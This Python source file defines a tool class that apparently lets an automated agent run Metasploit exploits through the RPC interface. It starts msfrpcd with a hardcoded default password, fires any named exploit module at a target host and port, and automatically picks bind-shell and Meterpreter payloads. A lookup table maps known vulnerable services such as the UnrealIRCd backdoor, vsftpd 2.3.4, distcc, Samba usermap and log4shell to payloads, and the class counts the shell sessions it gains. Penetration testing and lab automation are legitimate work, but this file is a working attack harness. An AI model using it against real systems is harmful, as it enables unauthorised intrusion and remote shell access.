from pymetasploit3.msfrpc import MsfRpcClient
import time
import logging
import subprocess
import socket
from src.tools.base import Tool, ToolResult

class MetasploitToolEnhanced(Tool):
    """Enhanced Metasploit framework RPC wrapper with detailed output capture"""
    
    def __init__(self, rpc_host: str = '127.0.0.1', rpc_port: int = 55553,
                 rpc_password: str = 'msf', timeout: int = 60):
        super().__init__(name="metasploit_exploit", description="Enhanced Metasploit exploitation tool")
        self.rpc_host = rpc_host
        self.rpc_port = rpc_port
        self.rpc_password = rpc_password
        self.timeout = timeout
        self.client = None
        self.logger = logging.getLogger(__name__)
    
    def _check_service_running(self) -> bool:
        """Check if Metasploit RPC service is running"""
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(5)
            result = sock.connect_ex((self.rpc_host, self.rpc_port))
            sock.close()
            return result == 0
        except Exception as e:
            self.logger.debug(f"Port check failed: {e}")
            return False
    
    def _start_rpc_service(self) -> bool:
        """Start Metasploit RPC service"""
        try:
            self.logger.info("Starting Metasploit RPC service...")
            
            check_cmd = ["which", "msfrpcd"]
            result = subprocess.run(check_cmd, capture_output=True, text=True)
            if result.returncode != 0:
                self.logger.error("msfrpcd not found. Install Metasploit Framework.")
                return False
            
            start_cmd = [
                "msfrpcd",
                "-U", "msf",
                "-P", self.rpc_password,
                "-a", self.rpc_host,
                "-p", str(self.rpc_port),
                "-S"
            ]
            
            self.logger.info(f"Executing: {' '.join(start_cmd)}")
            process = subprocess.Popen(
                start_cmd,
                stdout=subprocess.PIPE,
                stderr=subprocess.PIPE,
                text=True
            )
            
            time.sleep(5)
            
            if self._check_service_running():
                self.logger.info("Metasploit RPC service started successfully")
                return True
            else:
                self.logger.error("Failed to start Metasploit RPC service")
                try:
                    stdout, stderr = process.communicate(timeout=2)
                    if stderr:
                        self.logger.error(f"RPC start error: {stderr}")
                except subprocess.TimeoutExpired:
                    self.logger.warning("RPC start process still running (expected for daemon)")
                    process.terminate()
                return False
                
        except Exception as e:
            self.logger.error(f"Failed to start Metasploit RPC: {e}")
            return False
    
    def _ensure_service_running(self) -> bool:
        """Ensure Metasploit RPC service is running, start if needed"""
        if self._check_service_running():
            self.logger.debug("Metasploit RPC service already running")
            return True
        
        self.logger.warning("Metasploit RPC service not running, attempting to start...")
        return self._start_rpc_service()
    
    def _connect(self):
        """Establish RPC connection"""
        if self.client is None:
            try:
                if not self._ensure_service_running():
                    raise RuntimeError("Failed to start Metasploit RPC service")
                
                self.client = MsfRpcClient(
                    self.rpc_password,
                    server=self.rpc_host,
                    port=self.rpc_port
                )
                self.logger.info("Connected to Metasploit RPC")
            except Exception as e:
                self.logger.error(f"Failed to connect to Metasploit: {e}")
                raise
    
    def _get_module_options(self, module_path: str) -> dict:
        """Get module options and their metadata"""
        try:
            self._connect()
            if not self.client:
                return {}
            
            exploit = self.client.modules.use('exploit', module_path)
            
            # Handle different pymetasploit3 versions
            if hasattr(exploit, 'options'):
                options = exploit.options
                if isinstance(options, dict):
                    return options
                elif isinstance(options, list):
                    # Convert list to dict format
                    return {opt: {} for opt in options if isinstance(opt, str)}
            
            if hasattr(exploit, 'info'):
                info = exploit.info
                if isinstance(info, dict) and 'options' in info:
                    options = info['options']
                    if isinstance(options, dict):
                        return options
            
            # Fallback: try to get options via RPC call
            try:
                result = self.client.call('module.options', ['exploit', module_path])
                if result and isinstance(result, dict):
                    return result
            except Exception as rpc_error:
                self.logger.debug(f"RPC options call failed: {rpc_error}")
            
            return {}
        except Exception as e:
            self.logger.error(f"Failed to get module options for {module_path}: {e}")
            return {}
    
    def _supports_payload(self, module_path: str) -> bool:
        """Check if module supports payload configuration"""
        options = self._get_module_options(module_path)
        return 'PAYLOAD' in options
    
    def _supports_lhost_lport(self, module_path: str) -> bool:
        """Check if module supports LHOST/LPORT options"""
        options = self._get_module_options(module_path)
        return 'LHOST' in options and 'LPORT' in options
    
    def _analyze_exploit_output(self, output, session_count: int) -> str:
        """Analyze exploit output for specific failure patterns"""
        if not output:
            return "NO OUTPUT: No exploit output captured - check RPC connection"
        
        # Ensure output is a string
        if not isinstance(output, str):
            return f"Invalid output type: {type(output).__name__} - {str(output)[:100]}"
        
        output_lower = output.lower()
        analysis = []
        
        # Success indicators (check first)
        if session_count > 0:
            analysis.append(f"SESSION ESTABLISHED: Successfully created {session_count} session(s)")
            return "\n".join(analysis)
        
        # Metasploit-specific status patterns
        if "[-]" in output:
            # Extract error lines
            for line in output.split("\n"):
                if "[-]" in line:
                    analysis.append(f"MSF ERROR: {line.strip()}")
        
        if "[*]" in output and "started" in output_lower:
            analysis.append("EXPLOIT STARTED: Exploit handler/execution initiated")
        
        # Connection failures
        if "connection refused" in output_lower:
            analysis.append("CONNECTION REFUSED: Target port not open or service down")
        if "connection timed out" in output_lower or "timed out" in output_lower:
            analysis.append("TIMEOUT: Connection to target timed out")
        if "no route to host" in output_lower or "host unreachable" in output_lower:
            analysis.append("NETWORK UNREACHABLE: Cannot reach target host")
        if "connection reset" in output_lower:
            analysis.append("CONNECTION RESET: Target reset the connection")
        if "econnrefused" in output_lower:
            analysis.append("ECONNREFUSED: Socket connection refused by target")
        
        # Payload/Handler issues
        if "handler failed to bind" in output_lower:
            analysis.append("HANDLER BIND FAILED: Could not bind payload handler port (port in use?)")
        if "exploit aborted" in output_lower:
            analysis.append("EXPLOIT ABORTED: Exploit was aborted before completion")
        if "bad-chars" in output_lower:
            analysis.append("BAD CHARS: Payload contains bad characters for this target")
        if "payload too large" in output_lower or "payload size" in output_lower:
            analysis.append("PAYLOAD SIZE: Payload too large for available buffer")
        
        # Target vulnerability status
        if "target is not vulnerable" in output_lower or "not vulnerable" in output_lower:
            analysis.append("NOT VULNERABLE: Target appears patched or immune")
        if "this target may not be exploitable" in output_lower:
            analysis.append("MAY NOT BE EXPLOITABLE: Target conditions not met")
        if "incorrect version" in output_lower or "version mismatch" in output_lower:
            analysis.append("VERSION MISMATCH: Target version doesn't match exploit requirements")
        
        # IRC/UnrealIRCd specific patterns
        if "ircd" in output_lower or "irc" in output_lower:
            if "not an irc server" in output_lower:
                analysis.append("NOT IRC: Target is not running IRC service")
            if "unreal" not in output_lower and "backdoor" in output_lower:
                analysis.append("WRONG IRC VERSION: May not be UnrealIRCd with backdoor")
        
        # Service identification issues
        if "service not found" in output_lower or "unknown service" in output_lower:
            analysis.append("SERVICE UNKNOWN: Target service not recognized")
        if "could not connect" in output_lower:
            analysis.append("CONNECTION FAILED: Could not establish connection to target")
        
        # Exploit completion without session
        if "exploit completed" in output_lower and session_count == 0:
            analysis.append("NO SESSION: Exploit ran to completion but no shell obtained")
            analysis.append("POSSIBLE CAUSES: Target patched, wrong payload, firewall blocking callback")
        
        # Authentication issues
        if "authentication failed" in output_lower or "login failed" in output_lower:
            analysis.append("AUTH FAILED: Invalid credentials")
        if "access denied" in output_lower or "permission denied" in output_lower:
            analysis.append("ACCESS DENIED: Insufficient permissions")
        
        # Add raw output excerpt if no patterns matched
        if not analysis:
            # Include first 500 chars of output for debugging
            excerpt = output[:500].replace("\n", " | ")
            analysis.append(f"UNKNOWN FAILURE: No specific pattern matched")
            analysis.append(f"RAW OUTPUT: {excerpt}")
        
        return "\n".join(analysis)
    
    def _get_local_ip(self, target_ip: str) -> str:
        """Get local IP address used to reach the target"""
        try:
            # Create a dummy socket to determine the interface used to reach the target
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.settimeout(2)
            # Use port 80 as a dummy destination (doesn't need to be open)
            s.connect((target_ip, 80))
            local_ip = s.getsockname()[0]
            s.close()
            return local_ip
        except Exception as e:
            self.logger.debug(f"Could not determine local IP: {e}")
            return '127.0.0.1'

    def _select_payload(self, module_path: str, requested_payload: str = "") -> str:
        """
        Select appropriate payload based on module type and target OS.
        
        The module path typically indicates the target:
        - exploit/unix/... -> Unix payloads (cmd/unix/bind_perl, etc.)
        - exploit/linux/... -> Linux payloads
        - exploit/windows/... -> Windows payloads
        - exploit/multi/... -> Try generic, fall back to platform-specific
        """
        module_lower = module_path.lower()
        
        # CVE-specific payload mappings for known exploits
        # IMPORTANT: Prefer bind shells over reverse shells to avoid network routing issues
        cve_payload_map = {
            # IRC exploits
            "unreal_ircd": "cmd/unix/bind_perl",
            "irc": "cmd/unix/bind_perl",
            # FTP exploits
            "vsftpd_234": "cmd/unix/interact",
            "proftpd": "cmd/unix/bind_perl",
            # Misc Unix exploits
            "distcc_exec": "cmd/unix/bind_perl",
            "distcc": "cmd/unix/bind_perl",
            # Samba exploits - use cmd/unix for better compatibility
            "samba": "cmd/unix/bind_perl",
            "is_known_pipename": "cmd/unix/bind_perl",
            "usermap": "cmd/unix/bind_netcat",
            # Database exploits - use bind shells
            "postgres": "cmd/unix/bind_perl",
            "mysql": "cmd/unix/bind_perl",
            # Java exploits
            "tomcat": "java/meterpreter/bind_tcp",
            "java_rmi": "java/meterpreter/bind_tcp",
            "jboss": "java/meterpreter/bind_tcp",
            # Web exploits
            "struts": "cmd/unix/bind_perl",
            "apache_mod_cgi": "cmd/unix/bind_perl",
            "shellshock": "cmd/unix/bind_perl",
            "log4j": "cmd/unix/bind_perl",
            "log4shell": "cmd/unix/bind_perl",
            # PHP exploits
            "php": "php/bind_perl",
            # VNC exploits
            "vnc": "cmd/unix/bind_perl",
        }
        
        # Check for known CVE patterns first
        for pattern, payload in cve_payload_map.items():
            if pattern in module_lower:
                self.logger.info(f"Selected CVE-specific payload {payload} for module pattern '{pattern}'")
                return payload
        
        # OS-based payload selection
        if "/unix/" in module_lower or "/bsd/" in module_lower:
            payload = "cmd/unix/bind_perl"
            self.logger.info(f"Selected Unix payload: {payload}")
            return payload
            
        elif "/linux/" in module_lower:
            # Use cmd/unix/bind_perl for better cross-architecture compatibility
            # linux/x86/shell_bind_tcp fails on 64-bit systems
            payload = "cmd/unix/bind_perl"
            self.logger.info(f"Selected Linux payload: {payload}")
            return payload
            
        elif "/windows/" in module_lower:
            # Try x64 first for modern systems
            payload = "windows/x64/shell_bind_tcp"
            self.logger.info(f"Selected Windows payload: {payload}")
            return payload
            
        elif "/multi/" in module_lower:
            # Multi-platform - check for Java/Python indicators
            if "java" in module_lower or "tomcat" in module_lower:
                payload = "java/meterpreter/bind_tcp"
            elif "python" in module_lower:
                payload = "python/meterpreter/bind_tcp"
            elif "php" in module_lower:
                payload = "php/bind_perl"
            else:
                # Default to cmd/unix for multi - most common in CTF/lab environments
                payload = "cmd/unix/bind_perl"
            self.logger.info(f"Selected multi-platform payload: {payload}")
            return payload
        
        # If nothing matched and a valid payload was requested, use it
        if requested_payload and requested_payload not in ("", "generic/shell_bind_tcp"):
            self.logger.info(f"Using requested payload: {requested_payload}")
            return requested_payload
        
        # Last resort - try cmd/unix/bind_perl (works on most Unix systems)
        self.logger.warning(f"Could not determine payload for {module_path}, defaulting to cmd/unix/bind_perl")
        return "cmd/unix/bind_perl"

    def execute(self, **kwargs) -> ToolResult:
        """
        Execute Metasploit exploit with enhanced output capture
        
        Params:
            module: Exploit module path
            target: Target IP
            port: Target port
            payload: Payload to use (defaults to generic/shell_bind_tcp)
            lhost: Local host for reverse shell (not used for bind shells)
            lport: Local port for reverse shell (not used for bind shells)
        
        Returns:
            ToolResult with detailed session and failure information
        """
        start_time = time.time()
        params = kwargs
        
        if not self.validate_params(**params):
            return ToolResult(
                success=False,
                output="",
                error="Invalid parameters: module, target, port required",
                metadata={
                    "execution_time": 0,
                    "tool_name": "metasploit_exploit"
                }
            )
        
        try:
            if not self._ensure_service_running():
                return ToolResult(
                    success=False,
                    output="",
                    error="Metasploit RPC service is not available",
                    metadata={
                        "execution_time": 0,
                        "service_running": False,
                        "tool_name": "metasploit_exploit"
                    }
                )
            
            self._connect()
            
            if not self.client:
                return ToolResult(
                    success=False,
                    output="",
                    error="Failed to establish Metasploit RPC connection",
                    metadata={
                        "execution_time": 0,
                        "tool_name": "metasploit_exploit"
                    }
                )
            
            module_path = params['module']
            target = params['target']
            port = params['port']
            
            # Use intelligent payload selection based on module type
            requested_payload = params.get('payload', 'generic/shell_bind_tcp')
            payload = self._select_payload(module_path, requested_payload)
            
            # Load exploit module
            try:
                exploit = self.client.modules.use('exploit', module_path)
            except Exception as e:
                self.logger.error(f"Failed to load module {module_path}: {e}")
                return ToolResult(
                    success=False,
                    output="",
                    error=f"Failed to load Metasploit module '{module_path}'. It may not exist.",
                    metadata={
                        "execution_time": time.time() - start_time,
                        "tool_name": "metasploit_exploit"
                    }
                )
            
            # Get module options to check what's supported
            module_options = {}
            try:
                if hasattr(exploit, 'options') and isinstance(exploit.options, dict):
                    module_options = exploit.options
                elif hasattr(exploit, 'info') and isinstance(exploit.info, dict) and 'options' in exploit.info:
                    module_options = exploit.info['options']
                else:
                    # Try to get options as list and convert
                    if hasattr(exploit, 'options') and isinstance(exploit.options, list):
                        module_options = {opt: {} for opt in exploit.options if isinstance(opt, str)}
            except Exception as e:
                self.logger.debug(f"Could not determine module options: {e}")
            
            # Set required options
            exploit['RHOSTS'] = target
            exploit['RPORT'] = int(port)
            
            # Set payload only if module supports it
            payload_supported = 'PAYLOAD' in module_options
            payload_set_successfully = False
            
            if payload_supported:
                # Try primary payload first, then fallbacks
                payload_fallbacks = [
                    payload,  # Primary selection
                    "cmd/unix/bind_perl",  # Universal Unix fallback
                    "cmd/unix/interact",   # Simple interaction
                    "generic/shell_bind_tcp",  # Generic fallback
                ]
                
                for try_payload in payload_fallbacks:
                    try:
                        exploit['PAYLOAD'] = try_payload
                        self.logger.info(f"Set PAYLOAD to {try_payload}")
                        payload = try_payload  # Update to actually used payload
                        payload_set_successfully = True
                        break
                    except Exception as payload_error:
                        self.logger.warning(f"Payload {try_payload} not compatible: {payload_error}")
                        continue
                
                if not payload_set_successfully:
                    self.logger.warning("No compatible payload found, proceeding without explicit payload")
                    payload_supported = False
            else:
                self.logger.info(f"Module {module_path} does not support PAYLOAD option - using native payload delivery")
            
            # Set LHOST/LPORT only if module supports them (typically for reverse shells)
            lhost_lport_supported = 'LHOST' in module_options and 'LPORT' in module_options
            if lhost_lport_supported:
                # Determine LHOST
                lhost = params.get('lhost')
                if not lhost:
                    # Auto-detect LHOST if not provided
                    lhost = self._get_local_ip(target)
                    self.logger.info(f"Auto-detected LHOST: {lhost}")
                
                try:
                    exploit['LHOST'] = lhost
                except Exception as e:
                    self.logger.warning(f"Could not set LHOST: {e}")
                
                # Determine LPORT
                lport = params.get('lport')
                if not lport:
                    lport = 4444 # Default Metasploit port
                    
                try:
                    exploit['LPORT'] = lport
                except Exception as e:
                    self.logger.warning(f"Could not set LPORT: {e}")
            else:
                self.logger.info(f"Module {module_path} does not support LHOST/LPORT options")
            
            # Set additional options if provided and supported
            additional_options = ['TARGETURI', 'HTTPMethod', 'SSL', 'VHOST', 'Proxies']
            for option in additional_options:
                if option in params and option in module_options:
                    try:
                        exploit[option] = params[option]
                    except Exception as e:
                        self.logger.warning(f"Could not set {option}: {e}")
            
            self.logger.info(f"Executing exploit: {module_path} against {target}:{port}")
            
            # Create console to capture output
            console = self.client.consoles.console()
            
            # Execute exploit with output capture
            exploit_command = f"use {module_path}\n"
            exploit_command += f"set RHOSTS {target}\n"
            exploit_command += f"set RPORT {port}\n"
            
            # Only add payload command if supported
            if payload_supported:
                exploit_command += f"set PAYLOAD {payload}\n"
            
            # Only add LHOST/LPORT commands if supported
            if lhost_lport_supported:
                # Use the values we set in the exploit object (including auto-detected ones)
                try:
                    val_lhost = exploit['LHOST']
                    exploit_command += f"set LHOST {val_lhost}\n"
                except Exception:
                    if 'lhost' in params:
                        exploit_command += f"set LHOST {params['lhost']}\n"
                
                try:
                    val_lport = exploit['LPORT']
                    exploit_command += f"set LPORT {val_lport}\n"
                except Exception:
                    if 'lport' in params:
                        exploit_command += f"set LPORT {params['lport']}\n"
            
            # Add additional options if provided
            for option in additional_options:
                if option in params and option in module_options:
                    exploit_command += f"set {option} {params[option]}\n"
                
            exploit_command += "exploit\n"
            
            # Execute command and capture output
            console.write(exploit_command)
            
            # Wait for execution and capture output
            # Poll console until exploit completes or timeout
            max_wait = 30  # seconds
            poll_interval = 2
            waited = 0
            exploit_output = ""
            
            while waited < max_wait:
                time.sleep(poll_interval)
                waited += poll_interval
                
                console_data = console.read()
                
                # pymetasploit3 console.read() returns dict with 'data', 'busy', 'prompt'
                if isinstance(console_data, dict):
                    data = console_data.get("data", "")
                    if data:
                        exploit_output += data
                    # Stop polling if console is no longer busy
                    if not console_data.get("busy", False):
                        break
                elif isinstance(console_data, str):
                    exploit_output += console_data
                elif console_data is not None:
                    exploit_output += str(console_data)
            
            # Ensure exploit_output is a string
            if not exploit_output:
                exploit_output = "[No console output captured]"
            
            self.logger.debug(f"Captured exploit output ({len(exploit_output)} chars): {exploit_output[:500]}")
            
            # Check for sessions
            sessions = self.client.sessions.list
            session_count = len(sessions)
            
            execution_time = time.time() - start_time
            
            # Analyze exploit output for specific failure patterns
            failure_analysis = self._analyze_exploit_output(exploit_output, session_count)
            
            output = f"Exploit executed. Sessions: {session_count}\n"
            if session_count > 0:
                output += f"Session IDs: {list(sessions.keys())}\n"
            
            # Add detailed execution info for reporting
            output += f"\n=== METASPLOIT EXECUTION DETAILS ===\n"
            output += f"Target: {target}:{port}\n"
            output += f"Module: {module_path}\n"
            output += f"Payload: {payload}\n"
            output += f"Payload Supported: {payload_supported}\n"
            output += f"LHOST/LPORT Supported: {lhost_lport_supported}\n"
            output += f"Parameters: {params}\n"
            output += f"Commands:\n"
            output += f"  msfconsole -x \"use {module_path}\"\n"
            output += f"  set RHOSTS {target}\n"
            output += f"  set RPORT {port}\n"
            if payload_supported:
                output += f"  set PAYLOAD {payload}\n"
            if lhost_lport_supported:
                # Reflect actual values used
                try:
                    val_lhost = exploit['LHOST']
                    output += f"  set LHOST {val_lhost}\n"
                except Exception:
                    if 'lhost' in params:
                        output += f"  set LHOST {params['lhost']}\n"
                
                try:
                    val_lport = exploit['LPORT']
                    output += f"  set LPORT {val_lport}\n"
                except Exception:
                    if 'lport' in params:
                        output += f"  set LPORT {params['lport']}\n"
            output += f"  exploit\n"
            
            # Add captured exploit output
            output += f"\n=== EXPLOIT OUTPUT ===\n"
            output += exploit_output
            output += f"\n=== FAILURE ANALYSIS ===\n"
            output += failure_analysis
            
            commands = [
                f"use {module_path}",
                f"set RHOSTS {target}",
                f"set RPORT {port}"
            ]
            
            if payload_supported:
                commands.append(f"set PAYLOAD {payload}")
            
            if lhost_lport_supported:
                # Reflect the actual LHOST/LPORT used (including auto-detected values)
                try:
                    val_lhost = exploit['LHOST']
                    commands.append(f"set LHOST {val_lhost}")
                except Exception:
                    if 'lhost' in params:
                        commands.append(f"set LHOST {params['lhost']}")
                
                try:
                    val_lport = exploit['LPORT']
                    commands.append(f"set LPORT {val_lport}")
                except Exception:
                    if 'lport' in params:
                        commands.append(f"set LPORT {params['lport']}")
            
            # Add additional options to commands
            for option in additional_options:
                if option in params and option in module_options:
                    commands.append(f"set {option} {params[option]}")
                
            commands.append("exploit")
            
            return ToolResult(
                success=session_count > 0,
                output=output,
                error=None if session_count > 0 else f"No session established. {failure_analysis}",
                metadata={
                    "execution_time": execution_time,
                    "tool_name": "metasploit_exploit",
                    "exploit_output": exploit_output,
                    "failure_analysis": failure_analysis,
                    "sessions_established": session_count,
                    "module": module_path,
                    "payload": payload,
                    "target": target,
                    "port": port,
                    "payload_supported": payload_supported,
                    "lhost_lport_supported": lhost_lport_supported,
                    "module_options": list(module_options.keys()) if module_options else [],
                    "metasploit_commands": commands,
                    "parameters_sent": params
                }
            )
        
        except Exception as e:
            self.logger.error(f"Metasploit exploit failed: {e}")
            return ToolResult(
                success=False,
                output="",
                error=str(e),
                metadata={
                    "execution_time": time.time() - start_time,
                    "tool_name": "metasploit_exploit"
                }
            )
    
    def validate_params(self, **kwargs) -> bool:
        """Validate required parameters"""
        params = kwargs
        required = ['module', 'target', 'port']
        return all(param in params for param in required)
    
    def check_availability(self) -> ToolResult:
        """Check if Metasploit service is available and ready"""
        try:
            if not self._ensure_service_running():
                return ToolResult(
                    success=False,
                    output="",
                    error="Metasploit RPC service is not running and could not be started",
                    metadata={
                        "service_running": False,
                        "tool_name": "metasploit_exploit"
                    }
                )
            
            self._connect()
            if self.client and hasattr(self.client, 'modules'):
                return ToolResult(
                    success=True,
                    output="Metasploit RPC service is running and accessible",
                    error=None,
                    metadata={
                        "service_running": True,
                        "rpc_host": self.rpc_host,
                        "rpc_port": self.rpc_port,
                        "tool_name": "metasploit_exploit"
                    }
                )
            else:
                return ToolResult(
                    success=False,
                    output="",
                    error="Connected to RPC but client initialization failed",
                    metadata={
                        "service_running": True,
                        "client_initialized": False,
                        "tool_name": "metasploit_exploit"
                    }
                )
                
        except Exception as e:
            return ToolResult(
                success=False,
                output="",
                error=f"Metasploit availability check failed: {str(e)}",
                metadata={
                    "service_running": False,
                    "tool_name": "metasploit_exploit"
                }
            )
    
    def check_module(self, module_path: str) -> bool:
        """Check if module exists (for dry-run validation)"""
        try:
            self._connect()
            if self.client and hasattr(self.client, 'modules'):
                self.client.modules.use('exploit', module_path)
                return True
            else:
                self.logger.warning("Cannot check module - client not properly initialized")
                return False
        except Exception:
            return False

    def search_modules(self, query: str) -> list:
        """Search for Metasploit modules matching the query"""
        try:
            self._connect()
            if not self.client:
                return []
            
            modules = []
            
            # Try using pymetasploit3's modules.search method first
            try:
                if hasattr(self.client, 'modules') and hasattr(self.client.modules, 'search'):
                    res = self.client.modules.search(query)
                    if res:
                        for mod in res:
                            modules.append({
                                'name': mod.get('fullname', ''),
                                'description': mod.get('name', 'No description'),
                                'type': mod.get('type', 'unknown')
                            })
                        return modules
            except Exception as e:
                self.logger.debug(f"pymetasploit3 search failed: {e}")

            # Use RPC call for structured results if possible
            try:
                # The standard method is module.search
                res = self.client.call('module.search', [query])
                if isinstance(res, dict) and 'modules' in res:
                    return res['modules']
            except Exception as rpc_error:
                self.logger.debug(f"RPC search failed, falling back to console: {rpc_error}")
            
            # Fallback to console search
            console = self.client.consoles.console()
            console.write(f"search {query}\n")
            
            # Wait for output
            time.sleep(2)
            output = console.read()
            
            # Parse console output (simplified)
            if output and isinstance(output, str):
                for line in output.split('\n'):
                    line = line.strip()
                    if line.startswith('exploit/') or line.startswith('auxiliary/'):
                        parts = line.split()
                        if len(parts) > 0:
                            modules.append({
                                'name': parts[0],
                                'description': ' '.join(parts[1:]) if len(parts) > 1 else 'No description',
                                'type': parts[0].split('/')[0]
                            })
            
            return modules

        except Exception as e:
            self.logger.error(f"Search failed: {e}")
            return []